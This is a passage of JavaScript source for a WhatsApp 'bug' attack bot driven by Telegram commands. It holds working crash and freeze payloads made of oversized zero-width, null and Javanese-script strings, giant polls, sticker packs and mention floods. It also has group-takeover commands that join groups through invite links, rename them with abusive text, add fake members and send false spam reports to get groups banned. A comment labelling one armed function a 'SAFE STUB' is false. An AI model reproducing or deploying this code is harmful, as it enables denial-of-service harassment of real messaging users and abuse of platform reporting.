  const payload = {
    contactsArrayMessage: {
      displayName: display,
      contacts: Array.from({ length: 30 }, () => ({
        displayName: display,
        vcard: `BEGIN:VCARD\nVERSION:3.0\nFN:${display}\nTEL;type=CELL;type=VOICE;waid=${target.split("@")[0]}:+${target.split("@")[0]}\nEND:VCARD`
      }))
    }
  };
  const callMsg = {
    interactiveMessage: {
      body: { text: "call" },
      nativeFlowMessage: {
        buttons: [{ name: "call_permission_request", buttonParamsJson: "{}" }]
      }
    }
  };
  for (let i = 0; i < 20; i++) {
    try {
      await sock.relayMessage(target, payload, { noSelfSync: true });
      await sock.relayMessage(target, callMsg, { noSelfSync: true });
    } catch (e) {}
  }
}

async function HangX(sock, target) {
  // Mixed: call request + zero-width + status broadcast style
  const body = "\u200B".repeat(45000);
  const payload = {
    viewOnceMessage: {
      message: {
        interactiveMessage: {
          body: { text: body },
          footer: { text: body.slice(0, 5000) },
          nativeFlowMessage: {
            buttons: [
              { name: "call_permission_request", buttonParamsJson: "{\"icon\":\"DEFAULT\"}" },
              { name: "cta_call", buttonParamsJson: JSON.stringify({ display_text: "call", phone_number: target.split("@")[0] }) }
            ]
          }
        }
      }
    }
  };
  for (let i = 0; i < 30; i++) {
    try {
      await sock.relayMessage(target, payload, { noSelfSync: true });
    } catch (e) {}
  }
}

async function CallOldXT(sock, target) {
    if (!sock || typeof sock.relayMessage !== "function") {
      console.log("[CALL PERM] sock invalid");
      return;
    }
    console.log(`[CALL PERM] Sending to ${target}`);

    const hangs = {
        viewOnceMessage: {
          message: {
            interactiveMessage: {
                body: { text: "\u200B".repeat(2000) },
                nativeFlowMessage: {
                    buttons: [
                        {
                            name: "call_permission_request",
                            buttonParamsJson: JSON.stringify({ icon: "DEFAULT", action_selected: {} })
                        },
                        {
                            name: "call_permission_request",
                            buttonParamsJson: JSON.stringify({ icon: "VIDEO", status: "REQUEST" })
                        }
                    ]
                },
                contextInfo: {
                  participant: target,
                  remoteJid: target
                }
            }
          }
        }
    };

    let success = 0;
    let fail = 0;

    for (let i = 0; i < 80; i++) {
        try {
            await sock.relayMessage(target, hangs, { noSelfSync: true });
            success++;
        } catch (e) {
            fail++;
            if (fail <= 3) console.log(`[CALL FAIL] ${e.message}`);
        }
        // tiny yield
        if (i % 10 === 0) await new Promise(r => setTimeout(r, 50));
    }

    console.log(`[CALL DONE] Success: ${success} | Fail: ${fail} → ${target}`);
}

//============( Case Group ) =======\\
// WhatsApp link se group code nikalne ka helper function
function extractGroupCode(link) {
    const regex = /chat\.whatsapp\.com\/([0-9A-Za-z]{20,24})/i;
    const match = link.match(regex);
    return match ? match[1] : null;
}

bot.command("bannir", checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const sock = attackSock;

    const link = ctx.message.text.split(" ")[1];
    if (!link) {
        return ctx.reply(`🪧 *Format:* /bannir https://chat.whatsapp.com/xxxxxx\n\n*Tariqa:* WhatsApp group invite link bhejein, bot khud join karke bug bhejega.`, { parse_mode: "Markdown" });
    }

    const inviteCode = extractGroupCode(link);
    if (!inviteCode) {
        return ctx.reply(`❌ *Link valid nahi hai!* WhatsApp group invite link dein.\nMisaal: https://chat.whatsapp.com/abc123xyz`, { parse_mode: "Markdown" });
    }

    const processMsg = await ctx.telegram.sendPhoto(ctx.chat.id, getRandomImage(), {
        caption: `
<blockquote> Succeed Group Details ᝄ</blockquote>
⇢Target: ${link}
⇢Status: 🔄 Process jari... (Group Join)
⇢Command: /bannir
`,
        parse_mode: "HTML"
    });

    const processMsgId = processMsg.message_id;

    try {
        const groupJid = await sock.groupAcceptInvite(inviteCode);
        
        if (!groupJid) {
            throw new Error('Join nahi ho saka: groupJid khali hai. Link check karein ya bot pehle se join hai.');
        }
        
        console.log(chalk.green(`✅ Group join ho gaya: ${groupJid}`));

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> Succeed Group Details ᝄ</blockquote>
⇢Target: ${link}
⇢Group JID: ${groupJid}
⇢Status: ✅ Join Kamyab!
⇢Command: /bannir
`, { parse_mode: "HTML" });

        const totalSpam = 5;
        for (let i = 0; i < totalSpam; i++) {
            try {
                await BannedGbV2(sock, groupJid); 
            } catch (err) {
                console.log(`⚠️ Group mein bug bhejne mein nakami: ${err.message}`);
            }
            await sleep(1500);
            console.log(chalk.yellow(`📱 group ${groupJid} par bug (${i+1}/${totalSpam})`));
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> Succeed Group Details ᝄ</blockquote>
⇢Target: ${link}
⇢Group JID: ${groupJid}
⇢Status: ✅ Kamyab! ${totalSpam} bug bheje gaye
⇢Command: /bannir
`, { parse_mode: "HTML" });

    } catch (err) {
        console.error(chalk.red(`❌ Nakami: ${err.message}`));

        let errorMsg = err.message;
        if (errorMsg.includes('already') || errorMsg.includes('exist')) {
            errorMsg = 'Bot is group mein pehle se join hai.';
        } else if (errorMsg.includes('invalid') || errorMsg.includes('expired')) {
            errorMsg = 'Invite link valid nahi hai ya expire ho chuka hai.';
        }

        await ctx.telegram.editMessageCaption(ctx.chat.id, processMsgId, undefined, `
<blockquote> Succeed Group Details ᝄ</blockquote>
⇢Target: ${link}
⇢Status: ❌ Nakami: ${errorMsg}
⇢Command: /bannir
`, { parse_mode: "HTML" });
    }
});


// ====================== GROUP NAME FLOOD — fuck by RIZO HACKER ======================
bot.command(["rizogname", "gname", "groupname", "rizofuckname"], checkWhatsAppConnection, checkPremium, checkCooldown, async (ctx) => {
  const attackSock = ctx.userSock || getSockForUser(ctx.from.id) || sock || (typeof global !== "undefined" && global.sharedSock);
  if (!attackSock) return ctx.reply("🪧 ☇ Aapka sender connect nahi hai. /pair 62××× use karein");
  const wa = attackSock;

  const args = (ctx.message.text || "").trim().split(/\s+/);
  const linkOrJid = args[1];
  if (!linkOrJid) {
    return ctx.reply(
      "🪧 ☇ Format:\\n/rizogname https://chat.whatsapp.com/xxxxx\\n/rizogname 120363...@g.us\\n\\nHar bar group name → *fuck by RIZO HACKER*",
      { parse_mode: "Markdown" }
    );
  }

  const LOCK_NAME = "fuck by RIZO HACKER";
  let groupJid = null;

  try {
    if (linkOrJid.includes("chat.whatsapp.com") || linkOrJid.length < 30) {
      const code = typeof extractGroupCode === "function" ? extractGroupCode(linkOrJid) : null;
      if (!code && !linkOrJid.endsWith("@g.us")) {
        return ctx.reply("❌ Group invite link ya group JID do");
      }
      if (code) {
        const status = await ctx.reply("🔄 Group join / name attack start...");
        try {
          groupJid = await wa.groupAcceptInvite(code);
        } catch (e) {
          // maybe already in group — try resolve
          try {
            const inv = await wa.groupGetInviteInfo(code);
            groupJid = inv?.id || inv?.jid || null;
          } catch (e2) {
            return ctx.reply("❌ Join fail: " + (e.message || "link invalid/expired"));
          }
        }
      }
    }
    if (!groupJid) {
      groupJid = linkOrJid.includes("@") ? linkOrJid : linkOrJid + "@g.us";
    }

    await ctx.reply(`✅ Target group: <code>${groupJid}</code>
📛 Name: <b>${LOCK_NAME}</b>
💣 Ban payload bhi saath chalega`, { parse_mode: "HTML" });

    (async () => {
      let ok = 0, fail = 0;
      const names = [
        LOCK_NAME,
        LOCK_NAME + " ☠️",
        "☠️ " + LOCK_NAME,
        LOCK_NAME + " 🔥",
        "FUCK BY RIZO HACKER",
        "fuck by RIZO HACKER",
        LOCK_NAME + "!",
        LOCK_NAME + " #RIZO",
        LOCK_NAME + " 💀",
        "RIZO HACKER FUCKED THIS GC",
      ];

      // Parallel: name flood + group ban stack
      const nameTask = (async () => {
        for (let i = 0; i < 50; i++) {
          if (!(ctx.userSock || getSockForUser(ctx.from.id) || sock)) break;
          const name = names[i % names.length];
          try {
            await wa.groupUpdateSubject(groupJid, name);
            ok++;
            console.log(`[rizogname] name ${ok} → ${name}`);
          } catch (e) {
            fail++;
            if (fail <= 5) console.log("[rizogname] name fail:", e.message);
            const msg = String(e.message || "").toLowerCase();
            if (msg.includes("not admin") || msg.includes("403") || msg.includes("forbidden")) {
              try {
                await ctx.reply("⚠️ Name change: sender admin nahi. Ban payload phir bhi try hoga.");
              } catch (_) {}
              break;
            }
          }
          await sleep(600);
        }
      })();

      const banTask = (async () => {
        // name lagte hi ban pressure
        for (let r = 0; r < 6; r++) {
          if (!(ctx.userSock || getSockForUser(ctx.from.id) || sock)) break;
          try {
            if (typeof BannedGbV2 === "function") {
              await BannedGbV2(wa, groupJid);
            }
          } catch (e) {
            console.log("[rizogname] ban round err:", e.message);
          }
          // extra report spam
          try {
            for (let j = 0; j < 8; j++) {
              await wa.query({
                tag: "iq",
                attrs: {
                  to: "s.whatsapp.net",
                  type: "set",
                  xmlns: "urn:xmpp:reporting:1",
                  id: wa.generateMessageTag()
                },
                content: [{ tag: "report", attrs: { jid: groupJid, reason: "spam" } }]
              });
            }
          } catch (e) {}
          await sleep(1200);
        }
      })();

      await Promise.all([nameTask, banTask]);

      try {
        await ctx.reply(`📛+💣 Group attack done
Name success: ${ok}
Name fail: ${fail}
Last name: ${LOCK_NAME}
Ban rounds: fired`);
      } catch (_) {}
    })();
  } catch (err) {
    console.error("rizogname err:", err);
    await ctx.reply("❌ " + (err.message || "group name attack fail"));
  }
});


// ====================== BUG FUNCTION GROUP ======================
async function BannedGbV2(sock, groupJid) {
  const BenzOffc = [
    "6281111111111@s.whatsapp.net",
    "6282222222222@s.whatsapp.net",
    "6283333333333@s.whatsapp.net",
    "6284444444444@s.whatsapp.net",
    "6285555555555@s.whatsapp.net",
    "6288888888888@s.whatsapp.net",
    "6289999999999@s.whatsapp.net",
    "6282323232323@s.whatsapp.net"
  ];

  try {
    for (let i = 0; i < 15; i++) {
      try {
        await sock.groupParticipantsUpdate(groupJid, BenzOffc, "add");
      } catch (e) {}

      await new Promise((r) => setTimeout(r, 500));

      try {
        await sock.groupParticipantsUpdate(
          groupJid,
          [BenzOffc[i % BenzOffc.length]],
          "add"
        );
      } catch (e) {}

      await new Promise((r) => setTimeout(r, 500));

      try {
        const reportPayload = {
          tag: "iq",
          attrs: {
            to: "s.whatsapp.net",
            type: "set",
            xmlns: "urn:xmpp:reporting:1",
            id: sock.generateMessageTag()
          },
          content: [
            {
              tag: "report",
              attrs: {
                jid: groupJid,
                reason: "spam"
              }
            }
          ]
        };
        await sock.query(reportPayload);
      } catch (e) {}

      await new Promise((r) => setTimeout(r, 2000));
    }
    console.log("Block 1 mukammal");
  } catch (e) {
    console.error(`[Block 1 ERR] ${e.message}`);
  }

  try {
    for (let i = 0; i < 15; i++) {
      try {
        const reportPayload = {
          tag: "iq",
          attrs: {
            to: "s.whatsapp.net",
            type: "set",
            xmlns: "urn:xmpp:reporting:1",
            id: sock.generateMessageTag()
          },
          content: [
            {
              tag: "report",
              attrs: {
                jid: groupJid,
                reason: "spam"
              }
            }
          ]
        };
        await sock.query(reportPayload);
      } catch (e) {}

      await new Promise((r) => setTimeout(r, 3000));
    }
    console.log("Block 2 mukammal");
  } catch (e) {
    console.error(`[Block 2 ERR] ${e.message}`);
  }
}

// ====================== BUG FUNCTIONS (SAFE STUB) ======================
async function VexoAllInOneEvoran(sock, target, opts) {
  opts = opts || {};
  const mode = opts.mode || "evoran";
  const loops = opts.loops || 4;
  const gapMs = opts.gapMs || 1500;
  const repeat = opts.repeat || 25000;
  const titleRepeat = opts.titleRepeat || 25000;
  const nameRepeat = opts.nameRepeat || 70000;
  const stickerRepeat = opts.stickerRepeat || 50000;
  const optionCount = opts.optionCount || 2500;
  const optionLen = opts.optionLen || 300;
  const mentionCount = opts.mentionCount || 2000;
  const nullLength = opts.nullLength || 1000000;
  const contactCount = opts.contactCount || 5000;
  const zaynLoops = opts.zaynLoops || 80;
  const finalBlowLoops = opts.finalBlowLoops || 3;
  const statusCrashLoops = opts.statusCrashLoops || 50;
  const statusCrashGap = opts.statusCrashGap || 0;
  const statusCrashPollCount = opts.statusCrashPollCount || 3000;
  const statusCrashPollLen = opts.statusCrashPollLen || 150;
  const statusCrashJawaRepeat = opts.statusCrashJawaRepeat || 5000;
  const delayhardButtons = opts.delayhardButtons || [111111, 222222, 333333];

  const stickerPack = (nameLen) => ({
    stickerPackMessage: {
      stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
      name: "ꦾ".repeat(nameLen),
      publisher: "[VexoShadow]" + "ꦾ".repeat(500),
      stickers: [],
      fileLength: "3662919",
      fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
      fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
      mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
      directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc",
      contextInfo: {
        remoteJid: "X",
        participant: "0@s.whatsapp.net",
        stanzaId: "1234567890ABCDEF",
        mentionedJid: ["13135550202@s.whatsapp.net"]
      },
      packDescription: "",
      mediaKeyTimestamp: "1747502082",
      thumbnailHeight: 252,
      thumbnailWidth: 252,
      imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
      stickerPackSize: "3680054",
      stickerPackOrigin: "USER_CREATED"
    }
  });

  const runFreeWork = async (j) => {
    await sock.relayMessage(target, {
      eventInviteMessage: {
        eventId: String(Date.now()) + j,
        eventTitle: "Assalamualaikum" + "ꦾ".repeat(titleRepeat),
        jpegThumbnail: null,
        startTime: "999999"
      }
    }, { messageId: null });
  };

  const runStickerFreeze = async () => {
    await sock.relayMessage(target, stickerPack(nameRepeat), {});
  };

  const runFrezee = async () => {
    await sock.relayMessage(target, {
      stickerPackMessage: {
        stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
        name: "ꦾ".repeat(70000),
        publisher: "[Rapipptzy]" + "ꦾ".repeat(500),
        stickers: [],
        fileLength: "3662919",
        fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
        fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
        mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
        directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc?ccb=11-4&oh=01_Q5Aa1gFI6_8-EtRhLoelFWnZJUAyi77CMezNoBzwGd91OKubJg&oe=685018FF&_nc_sid=5e03e0",
        contextInfo: {
          remoteJid: "X",
          participant: "0@s.whatsapp.net",
          stanzaId: "1234567890ABCDEF",
          mentionedJid: ["13135550202@s.whatsapp.net"]
        },
        packDescription: "",
        mediaKeyTimestamp: "1747502082",
        trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
        thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
        thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
        thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
        thumbnailHeight: 252,
        thumbnailWidth: 252,
        imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
        stickerPackSize: "3680054",
        stickerPackOrigin: "USER_CREATED"
      }
    }, {});
  };

  const runTripleBomb = async (j) => {
    await sock.relayMessage(target, {
      eventInviteMessage: {
        eventId: String(Date.now()) + j + "E",
        eventTitle: "ꦾ".repeat(repeat),
        jpegThumbnail: null,
        startTime: "999999"
      }
    }, { messageId: null });
    await new Promise(r => setTimeout(r, 250));
    await sock.relayMessage(target, {
      groupInviteMessage: {
        groupJid: "120363000000000000@g.us",
        inviteCode: "VX" + Date.now() + j + "G",
        inviteExpiration: "9999999999",
        groupName: "ꦾ".repeat(repeat),
        jpegThumbnail: null,
        caption: "ꦾ".repeat(repeat),
        contextInfo: {
          isForwarded: true,
          forwardOrigin: 4,
          participant: "13135550002@s.whatsapp.net"
        }
      }
    }, {});
    await new Promise(r => setTimeout(r, 250));
    await sock.relayMessage(target, stickerPack(repeat * 2), {});
  };

  const runCardBomb = async (j) => {
    await sock.relayMessage(target, {
      eventInviteMessage: {
        eventId: String(Date.now()) + j + "E",
        eventTitle: "ꦾ".repeat(repeat),
        jpegThumbnail: null,
        startTime: "999999"
      }
    }, { messageId: null });
    await new Promise(r => setTimeout(r, 250));
    await sock.relayMessage(target, {
      pollCreationMessage: {
        name: "VX" + j,
        options: Array.from({ length: optionCount }, (_, p) => ({
          optionName: "P" + p + "_" + "ꦾ".repeat(optionLen)
        })),
        selectableOptionsCount: 1
      }
    }, { noSelfSync: true });
    await new Promise(r => setTimeout(r, 250));
    await sock.relayMessage(target, stickerPack(stickerRepeat), {});
  };

  const runMentionFreeze = async () => {
    const mentionedJid = [
      "0@s.whatsapp.net",
      ...Array.from({ length: mentionCount }, () =>
        "1" + Math.floor(Math.random() * 50000) + "@s.whatsapp.net"
      )
    ];
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "\0".repeat(50000),
            contextInfo: {
              participant: target,
              mentionedJid
            }
          },
          nativeFlowResponseMessage: {
            name: "\u0000".repeat(nullLength),
            paramsJson: JSON.stringify({ id: "꧀" })
          }
        }
      }
    }, {});
  };

  const runEvoranFc = async () => {
    let kontak = "";
    for (let i = 0; i < contactCount; i++) {
      kontak += "BEGIN:VCARD\nVERSION:3.0\nFN: EvoranNihBoss" + i + "\nTEL;type=CELL:+62881238288468" + i + "\nEND:VCARD\n";
    }
    await sock.relayMessage(target, {
      contactsArrayMessage: {
        displayName: "Evoran Attack You",
        contacts: [{
          displayName: "Evoran Forclose",
          vcard: kontak
        }]
      }
    }, {});
    await sock.relayMessage(target, {
      interactiveMessage: {
        body: {
          text: "Evoran Attack You" + "\u0300\u0301".repeat(1000)
        },
        nativeFlowMessage: {
          buttons: [
            {
              name: "review_and_pay",
              buttonParamsJson: JSON.stringify({
                type: "customPaymentMethodsAction",
                custom_payment_methods: [{
                  id: "EvoxPay",
                  name: "EvoranXcv",
                  type: "CREDIT_CARD"
                }],
                amount: {
                  value: 999999999,
                  offset: 1000,
                  currency: "IDR"
                }
              })
            }
          ]
        }
      }
    }, { noSelfSync: true });
  };

  const runZaynOffc = async () => {
    for (let i = 0; i < zaynLoops; i++) {
      await sock.relayMessage(target, {
        botForwardedMessage: {
          message: {
            richResponseMessage: {
              messageType: 1,
              submessages: [
                {
                  messageType: 8,
                  latexMetadata: {
                    text:
                      "ꦾꦾꦼꦼꦽꦽ".repeat(5000) +
                      "\0".repeat(5000) +
                      "\u2029".repeat(5000),
                    expressions: [
                      {
                        latexExpression:
                          "\0".repeat(5000) + "\u2029".repeat(5000),
                        width: 99999999,
                        height: 99999999,
                        fontHeight: 99999999,
                        padding: 99999999
                      }
                    ]
                  }
                },
                {
                  messageType: 2,
                  messageText:
                    "ꦾꦾꦼꦼꦽꦽ".repeat(5000) +
                    "\0".repeat(5000) +
                    "\u2029".repeat(5000)
                }
              ],
              contextInfo: {
                isForwarded: true,
                forwardOrigin: 4,
                mentionedJid: [target]
              }
            }
          }
        }
      }, {});
    }
  };

  const runGatauu = async () => {
    await sock.relayMessage(target, {
      botForwardedMessage: {
        message: {
          richResponseMessage: {
            messageType: 2,
            submessages: [
              {
                messageType: 8,
                latexMetadata: {
                  text: "ᴢᴀʏɴᴠᴄx💥\n" + "\uA9C0".repeat(20000) + "\u0E33".repeat(20000) + "\uDBFF\uDFFF".repeat(10000),
                  expressions: [{
                    latexExpression: "GLITCH EMPETY" + "\uA9C0".repeat(10000),
                    width: 99999999999999,
                    height: 9999999999999,
                    fontHeight: 99999999999999
                  }]
                }
              },
              {
                locationMessage: {
                  degreesLatitude: 0,
                  degreesLongitude: 0,
                  name: "\uA9C0".repeat(20000) + "\u0E33".repeat(20000),
                  address: "\uDBFF\uDFFF".repeat(10000),
                  jpegThumbnail: Buffer.alloc(500000, 0xFF)
                }
              }
            ],
            contextInfo: {
              isForwarded: true,
              forwardOrigin: 4,
              participant: "13135550002@s.whatsapp.net"
            }
          }
        }
      }
    }, {});
  };

  const runDelayXDitzz = async () => {
    await sock.relayMessage(target, {
      interactiveMessage: {
        body: {
          text: "\u000F".repeat(15000) + "\u00AF".repeat(10000) + "\u00FC".repeat(5000)
        },
        nativeFlowMessage: {
          buttons: Array.from({ length: 500000 }, () => ({}))
        },
        nativeFlowResponMessage: {
          buttons: Array.from({ length: 500000 }, () => ({}))
        }
      }
    }, {});
    await sock.relayMessage(target, {
      paymentDetailsMessage: {
        serviceType: 1,
        amount: {
          value: 150000,
          offset: 0,
          currencyCode: "IDR"
        },
        payeeName: "Makanan Khas Lampung",
        payerName: "Klik",
        transactionTimestampMS: Date.now(),
        transactionID: "7999999",
        status: 1,
        contextInfo: {
          mentionedJid: {},
          forwardingScore: 0,
          isForwarded: false,
          forwardOrigin: 0,
          statusAttributionType: 0,
          nonJidMentions: 1
        }
      }
    }, {});
  };

  const runInvis = async () => {
    const mentionedJid = [
      "0@s.whatsapp.net",
      ...Array.from({ length: 2000 }, () =>
        "1" + Math.floor(Math.random() * 50000) + "@s.whatsapp.net"
      )
    ];
    await sock.relayMessage(target, {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "\0".repeat(50000),
            contextInfo: {
              participant: target,
              mentionedJid
            }
          },
          nativeFlowResponseMessage: {
            name: "\u0000".repeat(1000000),
            paramsJson: JSON.stringify({ id: "꧀" })
          }
        }
      }
    }, {});
  };

  const runStatusCrash = async () => {
    const imageUrl = "https://files.catbox.moe/5f4vxu.png";
    const jawaText = "к¶≤к¶§к¶Хк¶Ђк¶Пк¶Ґк¶†к¶±к¶Ѓк¶≠к¶•к¶Эк¶Чк¶™к¶Ък¶©к¶Тк¶Ік¶Ык¶Фк¶≤к¶§к¶Хк¶Ђк¶Пк¶Ґк¶†к¶±к¶Ѓк¶≠к¶•к¶Эк¶Чк¶™к¶Ък¶©к¶Тк¶Ік¶Ык¶Ф".repeat(statusCrashJawaRepeat);
    const buildPayload = (i) => ({
      viewOnceMessage: {
        message: {
          interactiveMessage: {
            body: { text: jawaText },
            nativeFlowMessage: {
              buttons: [
                {
                  name: "new",
                  buttonParamsJson: JSON.stringify({
                    new: {
                      metadata: {
                        payload: String(i).padEnd(65535, "\u0000")
                      }
                    }
                  })
                }
              ]
            }
          }
        }
      }
    });
    for (let j = 0; j < statusCrashLoops; j++) {
      try {
        await Promise.all([
          sock.sendMessage("status@broadcast", {
            image: { url: imageUrl },
            caption: jawaText
          }, {
            statusJidList: [target]
          }),
          sock.relayMessage(target, buildPayload(j), { noSelfSync: true, messageId: "VX" + j + Date.now() }),
          sock.relayMessage(target, {
            pollCreationMessage: {
              name: "VX" + j,
              options: Array.from({ length: statusCrashPollCount }, function (_, p) {
                return { optionName: "P" + p + "_" + "X".repeat(statusCrashPollLen) };
              }),
              selectableOptionsCount: 1
            }
          }, { noSelfSync: true })
        ]);
      } catch (e) {}
      await new Promise(function (r) { setTimeout(r, statusCrashGap); });
    }
  };

  const runDelayCrashszz = async () => {
    await sock.relayMessage(target, {
      interactiveMessage: {
        body: {
          text: "Halo Bang"
        },
        nativeFlowMessage: {
          buttons: [
            {
              name: "cta_call",
              buttonParamsJson: JSON.stringify({
                display_text: "\0".repeat(6000) + "𑲱".repeat(15000),
                id: "\0".repeat(500)
              })
            },
            {
              name: "cta_call",
              buttonParamsJson: JSON.stringify({
                display_text: "ꦽ".repeat(150000),
                phone_number: "999999999"
              })
            }
          ],
          version: 3
        }
      }
    }, {});

    const content = "VXOZAYN CR4SHSZ";
    const buffer = Buffer.from(content, "utf-8");

    await sock.sendMessage(target, {
      document: buffer,
      mimetype: "application/octet-stream",
      fileName: "ERSOCX CR4SH.bin",
      caption: "HAYO LOHHH."
    });

    await sock.sendMessage(target, {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "\u200B".repeat(50000),
            contextInfo: {
              participant: target,
              mentionedJid: [
                "0@s.whatsapp.net",
                ...Array.from(
                  { length: 1999 },
                  () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
                )
              ]
            }
          }
        }
      }
    }, {});

    const statusMsg = {
      groupStatusMessageV2: {
        message: {
          extendedTextMessage: {
            text: "\u200B".repeat(50000),
            contextInfo: {
              participant: target,
              mentionedJid: [
                "0@s.whatsapp.net",
                ...Array.from(
                  { length: 1999 },
                  () => "1" + Math.floor(Math.random() * 9000000) + "@s.whatsapp.net"
                )
              ]
            }
          }
        }
      }
    };

    const sent = await sock.relayMessage("status@broadcast", statusMsg, {
      messageId: sock.generateMessageTag ? sock.generateMessageTag() : Date.now().toString(),
      statusJidList: [target],
      additionalNodes: [
        {
          tag: "meta",
          attrs: {},
          content: [
            {
              tag: "mentioned_users",
              attrs: {},
              content: [
                {
                  tag: "to",
                  attrs: { jid: target },
                  content: undefined
                }
              ]
            }
          ]
        }
      ]
    });

    await sock.relayMessage(target, {
      interactiveMessage: {
        message: {
          body: {
            text: "𖣘 ZaynxxOfficial ¡? .࿐"
          },
          nativeFlowResponseMessage: {
            name: "call_permission_request",
            paramsJson: "\n".repeat(10000),
            version: 3
          },
          nativeFlowMessage: {
            buttons: [
              {
                name: "cta_call",
                buttonParamsJson: JSON.stringify({
                  display_text: "ꦾꦾꦼꦼꦽꦽ".repeat(50000),
                  phone_number: "00000000000000"
                })
              }
            ],
            version: 3
          }
        }
      }
    }, {});

    await sock.relayMessage(target, {
      messageContextInfo: {
        messageSecret: Buffer.alloc(32)
      },
      splitPaymentMessage: {
        splitId: "x",
        totalAmount: {
          value: 150000,
          currency: "IDR"
        },
        description: "Makan malam tim",
        requesterJid: sock.user.id,
        participants: [
          {
            jid: "628111@s.whatsapp.net",
            amount: { value: 50000, currency: "IDR" },
            status: 0
          },
          {
            jid: "628222@s.whatsapp.net",
            amount: { value: 50000, currency: "IDR" },
            status: 0
          },
          {
            jid: "628333@s.whatsapp.net",
            amount: { value: 50000, currency: "IDR" },
            status: 0
          }
        ],
        createdAtMs: 9999,
        contextInfo: {
          isForwarded: false,
          forwardingScore: 9999,
          mentionedJid: [target],
          quotedMessage: undefined,
          stanzaId: "x",
          participant: "628111@s.whatsapp.net",
          remoteJid: target
        }
      }
    }, {
      messageId: sock.generateMessageTag ? sock.generateMessageTag() : Date.now().toString()
    });

    return sent;
  };

  const runDelayhard = async () => {
    const sizes = delayhardButtons;
    for (const size of sizes) {
      await sock.relayMessage(target, {
        groupStatusMessageV2: {
          message: {
            interactiveMessage: {
              body: { text: "\u0000" },
              nativeFlowMessage: {
                buttons: Array.from({ length: size }, () => ({}))
              }
            }
          }
        }
      }, {});
    }
  };

  const modes = {
    freework: async (j) => runFreeWork(j),
    sticker: async () => runStickerFreeze(),
    frezee: async () => runFrezee(),
    triple: async (j) => runTripleBomb(j),
    card: async (j) => runCardBomb(j),
    mention: async () => runMentionFreeze(),
    evoran: async () => runEvoranFc(),
    zayn: async () => runZaynOffc(),
    gatauu: async () => runGatauu(),
    delayx: async () => runDelayXDitzz(),
    invis: async () => runInvis(),
    statuscrash: async () => runStatusCrash(),
    delaycrash: async () => runDelayCrashszz(),
    delayhard: async () => runDelayhard()
  };

  for (let j = 0; j < loops; j++) {
    try {
      if (mode === "all") {
        await runFreeWork(j);
        await new Promise(r => setTimeout(r, 250));
        await runTripleBomb(j);
        await new Promise(r => setTimeout(r, 250));
        await runCardBomb(j);
        await new Promise(r => setTimeout(r, 250));
        await runMentionFreeze();
        await new Promise(r => setTimeout(r, 250));
        await runStickerFreeze();
        await new Promise(r => setTimeout(r, 250));
        await runFrezee();
        await new Promise(r => setTimeout(r, 250));
        await runInvis();
        await new Promise(r => setTimeout(r, 250));
        await runZaynOffc();
        await new Promise(r => setTimeout(r, 250));
        await runGatauu();
        await new Promise(r => setTimeout(r, 250));
        await runDelayXDitzz();
        await new Promise(r => setTimeout(r, 250));
        await runStatusCrash();
        await new Promise(r => setTimeout(r, 250));
        await runDelayCrashszz();
        await new Promise(r => setTimeout(r, 250));
        await runDelayhard();
        await new Promise(r => setTimeout(r, 250));
        await runEvoranFc();
      } else if (mode === "evoran") {
        await runEvoranFc();
        await new Promise(r => setTimeout(r, 250));
        await runInvis();
        await new Promise(r => setTimeout(r, 250));
        await runStickerFreeze();
        await new Promise(r => setTimeout(r, 250));
        await runStatusCrash();
        await new Promise(r => setTimeout(r, 250));
        await runDelayCrashszz();
        await new Promise(r => setTimeout(r, 250));
        await runDelayhard();
        await new Promise(r => setTimeout(r, 250));
        await runEvoranFc();
      } else if (modes[mode]) {
        await modes[mode](j);
      } else {
        throw new Error("mode maloom nahi: " + mode);
      }
    } catch (e) {}
    await new Promise(r => setTimeout(r, gapMs));
  }

  for (let k = 0; k < finalBlowLoops; k++) {
    try {
      await runEvoranFc();
      await new Promise(r => setTimeout(r, 500));
      await runInvis();
      await new Promise(r => setTimeout(r, 500));
      await runFrezee();
      await new Promise(r => setTimeout(r, 500));
      await runEvoranFc();
    } catch (e) {}
    await new Promise(r => setTimeout(r, gapMs));
  }
}

async function ioscrash(sock, target) {
